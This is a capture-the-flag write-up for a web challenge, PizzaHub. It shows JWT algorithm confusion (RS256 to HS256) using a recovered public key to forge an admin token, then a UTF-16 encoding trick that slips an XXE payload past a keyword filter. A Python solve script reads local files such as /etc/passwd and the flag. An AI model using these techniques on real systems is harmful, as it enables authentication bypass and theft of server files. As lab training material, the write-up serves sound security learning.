## PizzaHub

## Description

PizzaHub is launching soon. Take a peek behind the counter before the doors open.

## Exploitation

This challenge has two parts to it. First you need to pull off an algorithm confusion attack to go from RS256 to HS256 and upgrade your role from user to admin. Once  in as admin, there’s an XML inventory sync feature in the dashboard page that’s supposed to block XXE, but the filter is just checking for this words `DOCTYPE` and `ENTITY`, so it can be easily bypass.

The landing page is just a basic pizza ordering page with signup, login, and an admin endpoint that can only be access to users with high privileges role.

<img width="1903" height="899" alt="image" src="https://github.com/user-attachments/assets/2805effc-0c69-4a56-9684-11f6068ee192" />

After you sign up and log in, you land on a menu page. It shows the pizza menu, says more is coming soon, and has a notify button that acts like a waitlist signup for whatever you pick.

<img width="1909" height="917" alt="image" src="https://github.com/user-attachments/assets/66557e4f-b4a1-4511-8390-2fd70b8cc556" />

Playing around with the server a bit, the web framework is running Express, and logged in users get a session cookie, a jwt token. Decoding it shows it a RS256 algo jwt and the role as `user`.

<img width="1673" height="575" alt="image" src="https://github.com/user-attachments/assets/cf50d761-272e-4cf4-b0ca-5125c73f11ba" />

RS256 should ring a bell. The RS256-to-HS256 confusion attack is well known, but it usually requires the server’s public key. If none is exposed, we can use rsa sign2n python script with two valid JWTs from the server to recover the RSA modulus by calculating the GCD of values derived from their signatures, then use it to test whether the server is vulnerable.

```
└─$ python3 jwt_forgery.py eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJyb2xlIjoidXNlciIsImlhdCI6MTc5MTg3MzU1OSwiZXhwIjoxNzkxODgwNzU5fQ.fX3tAdbZ9h_CGzE6PAVIUixn1t7syE7oMFTr60R5ghT1x370WkckfTr7D1u1T4BA5y17s2xdnVZIi8SyQW7fpcT_ncyAhL6Z-E1WoPQ5P-SuCH8E7FCrjmx5REFyJs5dczVtaKJo9_B-cs8y-YUD5CCy__x3cqsAWp3LC5T1eJxbO1U1tgd520EUh0yqVA2MhcS1UJItvQ_bPM97st0YPDE9ufOx99LY4_L1T4BTbDmnuHk25OJGCwlFOzuqX-J_gqdtI42k6satjMU9DK4tkCHYLfE91mpVZeQ2X98qVLfSCqG6ZsoqRnuTabGzziSO9M4NrKHSJ0ejkzEQGOXYrQ eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJyb2xlIjoidXNlciIsImlhdCI6MTc5MTg3MzU5OCwiZXhwIjoxNzkxODgwNzk4fQ.Y_u3P3yyAI0EUuZ8x68wGIIfeOTkvQqbERRyka3QZvV_oryF5IuDjvyQp_ZwvEBaLjZ5Xe3s9cGAGWn5nQwxIfGMCjXENDjYxFODlhJZfT-2aboDPYaPs5F4I4HT9wgUGtkmASA_vZ-Prs5y4OYO6qCZGWAobfz4vgcRshDjclQWklfrj-Y8VuN81Ld0RapZsZP2fjmD44AlN102Yy-BKjOFwrnlvfnCjN-3qledfYnrG5Tl3pmfWAZ9crJBL8RikVDn7dMd1ruQ2wS7vpkmackRUFMMEtm8pu-v3ajn82RFHQ3w8N6tFlnhO_ylVBNL-hgy2CiA6QBpoKbpq5l-aw
[*] GCD:  0x1
[*] GCD:  0xb7c042312a0b291021764cbcdd3053eb77d8802c0145897b67c8c2a31776a0f9e713eec6c1a6813845a77798718c3990969362edf6a24f435297910a3226d7bbf7cdd9a791f87151586a74d77a8832760c56d57d7783f7b1cf1d12741af3c5b18af1741f2c98b8ff30938fb802e08dede2e48643e5b8c8fc585145a56f81217fff2b93163e34fe924125aac6c9e445631281f698ecf8264745c238f23e4881bd6bc34bde604ffc2f813e2a5866bd9bd31b2073c7cca0d307b96dd7befedc86bada060af1c87d2ff1963c3f1d566b10636263d47253996d7fa15a2295dac6b9c809995b8e5395d6c87149d73dc7a656708dc1ffbfb677a382a7ddc8280ffaeb81
[+] Found n with multiplier 1  :
 0xb7c042312a0b291021764cbcdd3053eb77d8802c0145897b67c8c2a31776a0f9e713eec6c1a6813845a77798718c3990969362edf6a24f435297910a3226d7bbf7cdd9a791f87151586a74d77a8832760c56d57d7783f7b1cf1d12741af3c5b18af1741f2c98b8ff30938fb802e08dede2e48643e5b8c8fc585145a56f81217fff2b93163e34fe924125aac6c9e445631281f698ecf8264745c238f23e4881bd6bc34bde604ffc2f813e2a5866bd9bd31b2073c7cca0d307b96dd7befedc86bada060af1c87d2ff1963c3f1d566b10636263d47253996d7fa15a2295dac6b9c809995b8e5395d6c87149d73dc7a656708dc1ffbfb677a382a7ddc8280ffaeb81
[+] Written to b7c042312a0b2910_65537_x509.pem
[+] Tampered JWT: b'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ICJ0ZXN0IiwgInJvbGUiOiAidXNlciIsICJpYXQiOiAxNzkxODczNTU5LCAiZXhwIjogMTc5MTk2MDA4Nn0.HlC7aoTSTdlx-H6zvJuC2Q168GtSgERwgQgYBefg4u0'
[+] Written to b7c042312a0b2910_65537_pkcs1.pem
[+] Tampered JWT: b'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ICJ0ZXN0IiwgInJvbGUiOiAidXNlciIsICJpYXQiOiAxNzkxODczNTU5LCAiZXhwIjogMTc5MTk2MDA4Nn0.RYEEfWb9l59CgPOdutfKFuVaAN8xOPqjbU_J925FFFk'
================================================================================
Here are your JWT's once again for your copypasting pleasure
================================================================================
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ICJ0ZXN0IiwgInJvbGUiOiAidXNlciIsICJpYXQiOiAxNzkxODczNTU5LCAiZXhwIjogMTc5MTk2MDA4Nn0.HlC7aoTSTdlx-H6zvJuC2Q168GtSgERwgQgYBefg4u0
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ICJ0ZXN0IiwgInJvbGUiOiAidXNlciIsICJpYXQiOiAxNzkxODczNTU5LCAiZXhwIjogMTc5MTk2MDA4Nn0.RYEEfWb9l59CgPOdutfKFuVaAN8xOPqjbU_J925FFFk
```
I tried both tokens, and only the first one worked, which confirms the alg confusion. Decoding it shows the header now says HS256 instead of RS256.

<img width="1877" height="600" alt="image" src="https://github.com/user-attachments/assets/cc47cf50-be0a-465e-adff-2fd8f3045403" />

Now that we know how it work, the next step is to turn the recovered public key into something we can use to forge admin role. JWT Editor in Burp lets you build a symmetric key, so I took the x509 public key file the script gave us and base64 encoded it.

```
└─$ base64 -w0 b7c042312a0b2910_65537_x509.pem | tr '+/' '-_' | tr -d '='
LS0tLS1CRUdJTiBQVUJMSUMgS0VZLS0tLS0KTUlJQklqQU5CZ2txaGtpRzl3MEJBUUVGQUFPQ0FROEFNSUlCQ2dLQ0FRRUF0OEJDTVNvTEtSQWhka3k4M1RCVAo2M2ZZZ0N3QlJZbDdaOGpDb3hkMm9Qbm5FKzdHd2FhQk9FV25kNWh4akRtUWxwTmk3ZmFpVDBOU2w1RUtNaWJYCnUvZk4yYWVSK0hGUldHcDAxM3FJTW5ZTVZ0VjlkNFAzc2M4ZEVuUWE4OFd4aXZGMEh5eVl1UDh3azQrNEF1Q04KN2VMa2hrUGx1TWo4V0ZGRnBXK0JJWC8vSzVNV1BqVCtra0VscXNiSjVFVmpFb0gybU96NEprZEZ3amp5UGtpQgp2V3ZEUzk1Z1Qvd3ZnVDRxV0dhOW05TWJJSFBIektEVEI3bHQxNzcrM0lhNjJnWUs4Y2g5TC9HV1BEOGRWbXNRClkySmoxSEpUbVcxL29Wb2lsZHJHdWNnSm1WdU9VNVhXeUhGSjF6M0hwbFp3amNIL3Y3WjNvNEtuM2Nnb0QvcnIKZ1FJREFRQUIKLS0tLS1FTkQgUFVCTElDIEtFWS0tLS0tCg==
```
Using the base64 string into JWT Editor as a symmetric key gives something we can actually use for signing the token from RS256 to HS256 algo. From there I edited the role field to admin and signed it.

<img width="1920" height="814" alt="image" src="https://github.com/user-attachments/assets/22ea930f-4725-45e8-9a54-d98d8b76bd51" />
<img width="1581" height="843" alt="image" src="https://github.com/user-attachments/assets/da0cd8ac-ad13-4d8e-b0b0-f4262d1878ea" />

And the forged admin token should land us into the admin dashboard.

<img width="1860" height="901" alt="image" src="https://github.com/user-attachments/assets/e7a3e496-f6d2-498c-95ef-ff92f9522afc" />

Inside the admin dashboard there’s an inventory sync page that says something like `Paste the XML feed from the supplier portal to preview how it will be parsed before it’s applied`. That immediately smells like XXE. I tried a normal XXE payload and got hit with `DOCTYPE or ENTITY is not allowed`. So there’s a filter, but it’s clearly just checking for those words as plain text, not actually parsing the XML to see what’s in it.

<img width="1920" height="873" alt="image" src="https://github.com/user-attachments/assets/28b28552-c768-4884-823d-f1b79fd85fdf" />

This should point to that the server might be scanning the raw body for the exact ASCII bytes of `<!DOCTYPE`, which in hex is `3c 21 44 4f 43 54 59 50 45`. So the trick is to send the same payload but encoded as UTF-16 instead of plain ASCII. In UTF-16, every character gets padded out to two bytes, and for normal ASCII characters the second byte is just `00`. So `<!DOCTYPE` turns into something like `3c 00 21 00 44 00 4f 00 43 00 54 00 59 00 50 00 45 00`, and now that exact byte sequence the filter is searching for just isn’t there anymore. The filter checks for `<!DOCTYPE` and finds nothing and lets it through.

**Solve Script**

```
#!/usr/bin/env python3
import sys, requests, re

url = "http://127.0.0.1:3000/admin/settings/preview"
cookies = {"session_id": "<value>"}

f = sys.argv[1] if len(sys.argv) > 1 else "/etc/passwd"

payload = """<?xml version="1.0" encoding="UTF-16"?>
<!DOCTYPE data [<!ENTITY file SYSTEM "file://%s">]>
<data>&file;</data>""" % f

payload = payload.encode("utf-16")

r = requests.post(url, data=payload, cookies=cookies, headers={"Content-Type":"application/xml"})
print(r.status_code)

m = re.search(r'<pre class="preview-block">(.*?)</pre>', r.text, re.S)
if not m:
    print("nope")
    sys.exit()

out = m.group(1)
out = out.replace("&lt;","<").replace("&gt;",">").replace("&amp;","&")
print(out)
--------------------------------------------------------------------------
└─$ python3 solve.py /flag.txt
200
<data>flag{ddb0335c6ce97e4d9e6a7dd2cb2ab96e}
</data>
```
